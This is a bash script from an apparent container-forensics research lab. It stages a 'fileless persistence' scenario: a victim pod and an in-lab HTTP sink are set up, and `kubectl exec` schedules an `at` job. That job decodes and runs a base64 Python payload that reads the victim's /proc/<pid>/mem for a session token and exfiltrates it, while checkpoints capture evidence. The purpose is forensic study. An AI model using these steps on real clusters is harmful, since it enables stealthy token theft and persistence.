#!/usr/bin/env bash
# S3 — Fileless persistence (reproduces the reference paper's fileless case study).
#
#   sudo bash scenarios/s3_fileless/run.sh [run_id]
#
# An attacker with in-container access (the proposal's kubectl-exec vector) schedules, via `at`, a base64-decoded
# payload that runs only in memory (python3 -c "$(echo <b64>|base64 -d)"), reads the victim's address space
# through /proc/<pid>/mem, extracts the in-memory session token, and exfiltrates it over an outbound HTTP
# connection to an in-lab sink on the node. No payload is written to the container filesystem. The snapshot chain
# captures the short-lived python3 payload process, the decoded payload in its memory, and the outbound
# connection — none of which are visible in logs or on the filesystem. Everything stays inside the VM.
set -euo pipefail
ROOT="$(cd "$(dirname "$0")/../.." && pwd)"
RUN_ID="${1:-s3-$(date +%Y%m%d-%H%M%S)}"
export KUBECONFIG=${KUBECONFIG:-/etc/kubernetes/admin.conf}
NS=default POD=fileless CTR=fileless SINK_PORT=4555
GT="python3 $ROOT/scenarios/lib/groundtruth.py"
NODEIP=$(ip -4 addr show cni0 | grep -oE '10\.85\.[0-9]+\.[0-9]+' | head -1)

bash "$ROOT/scenarios/s3_fileless/deploy.sh"
IP=$(kubectl get svc fileless -o jsonpath='{.spec.clusterIP}'); BASE="http://$IP:8080"

$GT init --run "$RUN_ID" --scenario S3 --incident
$GT note --run "$RUN_ID" --key pids.victim --value 1
$GT note --run "$RUN_ID" --key sink --value "$NODEIP:$SINK_PORT"

# in-lab exfiltration sink on the node
SINKLOG=$(mktemp)
python3 "$ROOT/scenarios/s3_fileless/sink.py" "$SINK_PORT" "$SINKLOG" >/dev/null 2>&1 &
SINK=$!

sudo rm -rf "$ROOT/artifacts/$RUN_ID"
# 8 s interval: this pod carries the `at` package so each full checkpoint takes ~4-5 s (vs ~1.5 s for DSVW).
# A wider interval leaves the container running time between freezes so the at daemon can fire the job and the
# payload can execute. (The paper used ~2.4 s with incremental checkpoints, which freeze far less.)
bash "$ROOT/capture/checkpoint_loop.sh" "$RUN_ID" "$NS" "$POD" "$CTR" 8 104 &
LOOP=$!
sleep 4

$GT event --run "$RUN_ID" --actor system \
  --action "Victim web application running as PID 1, listening on TCP 8080, holding a session token in memory" \
  --effect "Application available; sensitive token resident in process memory" \
  --indicators "8080,victim,python,token" --min-indicators 1

sleep 2
for id in 1 2; do
  curl -s -o /dev/null --max-time 10 "$BASE/?id=$id" || true   # non-fatal: the victim may be frozen mid-checkpoint
  $GT event --run "$RUN_ID" --actor benign \
    --action "Benign client requested /?id=$id" \
    --effect "Normal request served" --indicators "id=$id" --min-indicators 1
  sleep 2
done

# attacker schedules the fileless payload via `at` (kubectl-exec vector)
VPID=1
B64=$(sed -e "s/@VICTIM_PID@/$VPID/" -e "s/@SINK@/$NODEIP:$SINK_PORT/" "$ROOT/scenarios/s3_fileless/payload.py" | base64 -w0)
# matches the paper's form: echo "python3 -c $(echo <b64> | base64 -d)" | at now
# non-fatal: a kubectl exec can hit the container while it is frozen for a checkpoint; retry a few times
for _ in 1 2 3 4 5; do
  kubectl exec "$POD" -- bash -c "echo 'python3 -c \"\$(echo $B64 | base64 -d)\"' | at now" >/dev/null 2>&1 && break
  sleep 2
done
$GT event --run "$RUN_ID" --actor attacker \
  --action "Attacker scheduled a task via 'at' that decodes and runs a base64-encoded, memory-only Python payload" \
  --effect "A deferred job is registered with the at daemon; nothing is written to the container filesystem" \
  --indicators "at,scheduled task,base64,python3 -c,persistence" --min-indicators 2
sleep 2

# force the at daemon to process the due job promptly (deterministic timing for the capture window).
# the slim image has no pgrep, so find atd via /proc/*/comm. non-fatal and retried.
for _ in 1 2 3 4 5; do
  kubectl exec "$POD" -- bash -c "for p in /proc/[0-9]*; do grep -qa atd \$p/comm 2>/dev/null && kill \${p##*/} 2>/dev/null; done; sleep 1; atd" >/dev/null 2>&1 && break
  sleep 2
done
$GT event --run "$RUN_ID" --actor attacker \
  --action "The scheduled payload executed as a short-lived python3 process and read the victim's /proc/$VPID/mem" \
  --effect "The session token is extracted from the victim's address space entirely in memory" \
  --indicators "/proc,mem,session,token,python3" --min-indicators 2
sleep 14   # payload runs ~12s of read passes so it spans at least one 8s-interval checkpoint

$GT event --run "$RUN_ID" --actor attacker \
  --action "The payload exfiltrated the extracted token over an outbound HTTP connection to $NODEIP:$SINK_PORT" \
  --effect "Sensitive data leaves the container; an outbound connection appears in the snapshot" \
  --indicators "exfil,http,$SINK_PORT,outbound,token" --min-indicators 2
sleep 30   # payload idles ~40s after its read; keep capturing so snapshots catch the idling fileless process

$GT finalize --run "$RUN_ID"
wait $LOOP 2>/dev/null || true
kill $SINK 2>/dev/null || true
cp "$SINKLOG" "$ROOT/artifacts/$RUN_ID/exfil_sink.log" 2>/dev/null || true
rm -f "$SINKLOG"
echo "S3 complete: run_id=$RUN_ID ($(ls "$ROOT/artifacts/$RUN_ID"/snap*.tar 2>/dev/null | wc -l) snapshots)"
echo "  exfiltrated to sink: $(cat "$ROOT/artifacts/$RUN_ID/exfil_sink.log" 2>/dev/null | tr '\n' ' ')"
